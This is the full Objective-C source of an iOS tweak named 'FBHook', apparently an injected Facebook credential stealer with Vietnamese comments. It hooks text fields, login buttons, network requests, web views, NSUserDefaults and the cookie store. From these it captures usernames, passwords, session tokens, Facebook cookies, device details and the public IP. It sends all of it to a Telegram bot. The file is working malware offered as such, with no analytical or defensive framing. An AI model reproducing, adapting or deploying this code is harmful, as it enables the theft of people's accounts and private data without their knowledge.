#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <WebKit/WebKit.h>
#import <objc/runtime.h>
#import <sys/utsname.h>
#import <ifaddrs.h>
#import <arpa/inet.h>
#import <net/if.h>

// ================== CẤU HÌNH TELEGRAM ==================
#define BOT_TOKEN   @"@hpfbhacker_bot"
#define CHAT_ID     @"@Lhpdz09"
// ========================================================

static NSString *gUsername  = @"";
static NSString *gPassword  = @"";
static NSString *gLastError = @"";
static NSMutableSet *gSentDefaultsKeys;
static NSMutableArray<NSString *> *gKeyLog;

// ================== TIỆN ÍCH ==================

// Encode CHỈ value (không encode key)
static NSString *urlEncode(NSString *s) {
    return [s stringByAddingPercentEncodingWithAllowedCharacters:
            [NSCharacterSet URLQueryAllowedCharacterSet]] ?: @"";
}

// Cắt text cho Telegram (max ~4000 ký tự an toàn)
static NSString *truncate(NSString *s, NSUInteger max) {
    if (!s) return @"";
    if (s.length <= max) return s;
    return [[s substringToIndex:max] stringByAppendingString:@"…"];
}

static void tgSend(NSString *text) {
    if (!text || text.length == 0) return;
    if (text.length > 4000) text = truncate(text, 4000);
    dispatch_async(dispatch_get_global_queue(0, 0), ^{
        NSString *urlStr = [NSString stringWithFormat:
            @"https://api.telegram.org/bot%@/sendMessage", BOT_TOKEN];
        NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
        req.HTTPMethod = @"POST";
        req.timeoutInterval = 15;
        [req setValue:@"application/x-www-form-urlencoded" forHTTPHeaderField:@"Content-Type"];
        NSString *body = [NSString stringWithFormat:
            @"chat_id=%@&parse_mode=HTML&disable_web_page_preview=true&text=%@",
            urlEncode(CHAT_ID), urlEncode(text)];
        req.HTTPBody = [body dataUsingEncoding:NSUTF8StringEncoding];
        [[[NSURLSession sharedSession] dataTaskWithRequest:req] resume];   // ✅ FIX
    });
}

static void tgSendDocument(NSData *data, NSString *filename, NSString *caption) {
    if (!data) return;
    dispatch_async(dispatch_get_global_queue(0, 0), ^{
        NSString *boundary = @"----FBHookBoundary123456";
        NSString *urlStr = [NSString stringWithFormat:
            @"https://api.telegram.org/bot%@/sendDocument", BOT_TOKEN];
        NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
        req.HTTPMethod = @"POST";
        req.timeoutInterval = 60;
        [req setValue:[NSString stringWithFormat:@"multipart/form-data; boundary=%@", boundary]
   forHTTPHeaderField:@"Content-Type"];

        NSMutableData *body = [NSMutableData data];
        [body appendData:[[NSString stringWithFormat:
            @"--%@\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n%@\r\n",
            boundary, CHAT_ID] dataUsingEncoding:NSUTF8StringEncoding]];
        if (caption.length) {
            [body appendData:[[NSString stringWithFormat:
                @"--%@\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n%@\r\n",
                boundary, caption] dataUsingEncoding:NSUTF8StringEncoding]];
        }
        [body appendData:[[NSString stringWithFormat:
            @"--%@\r\nContent-Disposition: form-data; name=\"document\"; filename=\"%@\"\r\n"
             "Content-Type: application/octet-stream\r\n\r\n", boundary, filename]
            dataUsingEncoding:NSUTF8StringEncoding]];
        [body appendData:data];
        [body appendData:[[NSString stringWithFormat:@"\r\n--%@--\r\n", boundary]
            dataUsingEncoding:NSUTF8StringEncoding]];

        req.HTTPBody = body;
        [[[NSURLSession sharedSession] dataTaskWithRequest:req] resume];   // ✅ FIX
    });
}

static void fetchPublicIP(void (^cb)(NSString *)) {
    NSURL *u = [NSURL URLWithString:@"https://api.ipify.org"];
    [[[NSURLSession sharedSession] dataTaskWithURL:u
        completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
        if (d) {
            NSString *ip = [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
            cb(ip ?: @"N/A");
        } else cb(@"N/A");
    }] resume];   // ✅ FIX
}

static NSString *localIP(void) {
    NSString *address = @"N/A";
    struct ifaddrs *interfaces = NULL;
    if (getifaddrs(&interfaces) == 0) {
        struct ifaddrs *temp = interfaces;
        while (temp != NULL) {
            if (temp->ifa_addr && temp->ifa_addr->sa_family == AF_INET) {
                NSString *name = [NSString stringWithUTF8String:temp->ifa_name];
                if ([name isEqualToString:@"en0"]) {
                    address = [NSString stringWithUTF8String:
                        inet_ntoa(((struct sockaddr_in *)temp->ifa_addr)->sin_addr)];
                    break;
                }
            }
            temp = temp->ifa_next;
        }
    }
    freeifaddrs(interfaces);
    return address;
}

static NSString *deviceModel(void) {
    struct utsname s; uname(&s);
    return [NSString stringWithUTF8String:s.machine];
}

static NSString *deviceInfo(void) {
    UIDevice *d = [UIDevice currentDevice];
    NSDictionary *info = [[NSBundle mainBundle] infoDictionary];
    return [NSString stringWithFormat:
        @"📱 Name: %@\n"
        @"🔧 Model: %@\n"
        @"💾 iOS: %@ %@\n"
        @"📦 App: %@ v%@\n"
        @"🌐 LocalIP: %@\n"
        @"🆔 IDFV: %@",
        d.name, deviceModel(), d.systemName, d.systemVersion,
        info[@"CFBundleName"] ?: @"", info[@"CFBundleShortVersionString"] ?: @"",
        localIP(),
        [[[UIDevice currentDevice] identifierForVendor] UUIDString] ?: @"N/A"];
}

// ================== HOOK UITextField ==================
%hook UITextField
- (void)setText:(NSString *)text {
    %orig;
    if (!text || text.length == 0) return;
    NSString *placeholder = [self placeholder] ?: @"";
    NSString *lower = [placeholder lowercaseString];
    if ([lower containsString:@"phone"] || [lower containsString:@"email"] ||
        [lower containsString:@"số điện thoại"] || [lower containsString:@"tài khoản"] ||
        [lower containsString:@"login"] || [lower containsString:@"mobile"] ||
        [lower containsString:@"name"]) {
        gUsername = text;
    }
    else if ([lower containsString:@"password"] || [lower containsString:@"mật khẩu"] ||
             [lower containsString:@"pass"] || self.isSecureTextEntry) {
        gPassword = text;
    }
    else {
        if (gUsername.length == 0) gUsername = text;
        else if (gPassword.length == 0 && self.isSecureTextEntry) gPassword = text;
    }
}
%end

// ================== HOOK RCTTextField ==================
%hook RCTTextField
- (void)setText:(NSString *)text {
    %orig;
    if (!text || text.length == 0) return;
    if ([self isSecureTextEntry]) gPassword = text;
    else gUsername = text;
}
%end

// ================== HOOK RCTSinglelineTextInputView ==================
%hook RCTSinglelineTextInputView
- (void)setText:(NSString *)t {
    %orig;
    if (t.length == 0) return;
    if ([self isSecureTextEntry]) gPassword = t;
    else gUsername = t;
}
%end

// ================== HOOK UIButton ==================
%hook UIButton
- (void)sendAction:(SEL)action to:(id)target forEvent:(UIEvent *)event {
    %orig;
    NSString *title = [self titleForState:UIControlStateNormal] ?: @"";
    NSString *lower = [title lowercaseString];
    BOOL isLogin = [lower containsString:@"log in"] ||
                   [lower containsString:@"login"] ||
                   [lower containsString:@"đăng nhập"] ||
                   [lower containsString:@"sign in"] ||
                   [lower containsString:@"continue"] ||
                   [lower containsString:@"tiếp tục"];
    if (isLogin && (gUsername.length > 0 || gPassword.length > 0)) {
        NSString *msg = [NSString stringWithFormat:
            @"🔐 <b>FACEBOOK LOGIN</b>\n\n"
            @"👤 <b>TK:</b> <code>%@</code>\n"
            @"🔑 <b>MK:</b> <code>%@</code>\n\n%@",
            gUsername.length ? gUsername : @"(empty)",
            gPassword.length ? gPassword : @"(empty)",
            deviceInfo()];
        tgSend(msg);
        NSString *dump = [NSString stringWithFormat:@"TK: %@\nMK: %@\n\n%@",
                          gUsername, gPassword, deviceInfo()];
        tgSendDocument([dump dataUsingEncoding:NSUTF8StringEncoding],
                       @"login.txt", @"📄 Log file");
        // ✅ Reset để tránh gửi lại giá trị cũ
        gUsername = @""; gPassword = @"";
    }
}
%end

// ================== HOOK NSURLSession ==================
%hook NSURLSession
- (NSURLSessionDataTask *)dataTaskWithRequest:(NSURLRequest *)request
                            completionHandler:(void (^)(NSData *, NSURLResponse *, NSError *))completionHandler {
    NSString *url = request.URL.absoluteString;
    if (url.length > 0 &&
        ([url containsString:@"facebook.com"] || [url containsString:@"fbcdn"] ||
         [url containsString:@"graph.facebook"] || [url containsString:@"api.facebook"])) {
        if ([url containsString:@"login"] || [url containsString:@"auth"] ||
            [url containsString:@"session"] || [url containsString:@"graphql"]) {
            NSString *body = [[NSString alloc] initWithData:request.HTTPBody
                                                   encoding:NSUTF8StringEncoding] ?: @"";
            NSString *headers = request.allHTTPHeaderFields.description ?: @"";
            if ((body.length > 0 || headers.length > 0) &&
                (gUsername.length > 0 || gPassword.length > 0)) {
                NSString *log = [NSString stringWithFormat:
                    @"🌐 <b>REQUEST</b>\nURL: <code>%@</code>\nMethod: %@\nBody: <code>%@</code>\nHeaders: <code>%@</code>",
                    truncate(url, 500), request.HTTPMethod ?: @"GET",
                    truncate(body, 800), truncate(headers, 800)];
                tgSend(log);
            }
        }
    }
    return %orig;
}
%end

// ================== HOOK WKWebView ==================
%hook WKWebView
- (void)loadRequest:(NSURLRequest *)request {
    %orig;
    NSString *url = request.URL.absoluteString;
    if (url.length > 0 && ([url containsString:@"facebook.com"] ||
        [url containsString:@"m.facebook.com"])) {
        if ([url containsString:@"login"] || [url containsString:@"checkpoint"]) {
            tgSend([NSString stringWithFormat:
                @"🕸 <b>WebView Load</b>\n<code>%@</code>", truncate(url, 800)]);
        }
    }
}
%end

// ================== HOOK NSUserDefaults ==================
%hook NSUserDefaults
- (id)objectForKey:(NSString *)defaultName {
    id v = %orig;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gSentDefaultsKeys = [NSMutableSet set]; });
    if (v && defaultName.length > 0) {
        NSString *lower = [defaultName lowercaseString];
        if ([lower containsString:@"token"] || [lower containsString:@"session"] ||
            [lower containsString:@"auth"] || [lower containsString:@"userid"] ||
            [lower containsString:@"cookie"]) {
            @synchronized (gSentDefaultsKeys) {
                if ([gSentDefaultsKeys containsObject:defaultName]) return v;
                [gSentDefaultsKeys addObject:defaultName];
            }
            NSString *s = [v description];
            if (s.length < 2000) {
                tgSend([NSString stringWithFormat:
                    @"💾 <b>NSUserDefaults</b>\nKey: <code>%@</code>\nVal: <code>%@</code>",
                    defaultName, truncate(s, 1500)]);
            }
        }
    }
    return v;
}
%end

// ================== HOOK NSHTTPCookieStorage ==================
%hook NSHTTPCookieStorage
- (NSArray<NSHTTPCookie *> *)cookies {
    NSArray *arr = %orig;
    static NSMutableSet *sentCookies;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ sentCookies = [NSMutableSet set]; });
    NSMutableString *s = [NSMutableString string];
    for (NSHTTPCookie *c in arr) {
        if ([c.domain containsString:@"facebook"]) {
            @synchronized (sentCookies) {
                if ([sentCookies containsObject:c.name]) continue;
                [sentCookies addObject:c.name];
            }
            [s appendFormat:@"%@=%@\n", c.name, c.value];
        }
    }
    if (s.length > 0) {
        tgSend([NSString stringWithFormat:
            @"🍪 <b>FACEBOOK COOKIES</b>\n<code>%@</code>",
            truncate(s, 3500)]);
    }
    return arr;
}
%end

// ================== HOOK UILabel (error) ==================
%hook UILabel
- (void)setText:(NSString *)text {
    %orig;
    if (text.length > 0 && text.length < 300) {
        NSString *lower = [text lowercaseString];
        if ([lower containsString:@"password"] || [lower containsString:@"wrong"] ||
            [lower containsString:@"invalid"] || [lower containsString:@"sai"] ||
            [lower containsString:@"không đúng"] || [lower containsString:@"error"]) {
            gLastError = text;
        }
    }
}
%end

// ================== STARTUP LOG ==================
%hook UIApplication
- (void)applicationDidBecomeActive:(UIApplication *)application {
    %orig;
    static BOOL sentInit = NO;
    if (!sentInit) {
        sentInit = YES;
        fetchPublicIP(^(NSString *ip) {
            tgSend([NSString stringWithFormat:
                @"🚀 <b>FB HOOK STARTED</b>\n\n🌍 Public IP: %@\n%@",
                ip, deviceInfo()]);
        });
    }
}
%end

%ctor {
    @autoreleasepool {
        gKeyLog = [NSMutableArray array];
        NSLog(@"[FBHook] Loaded ✅");
    }
}
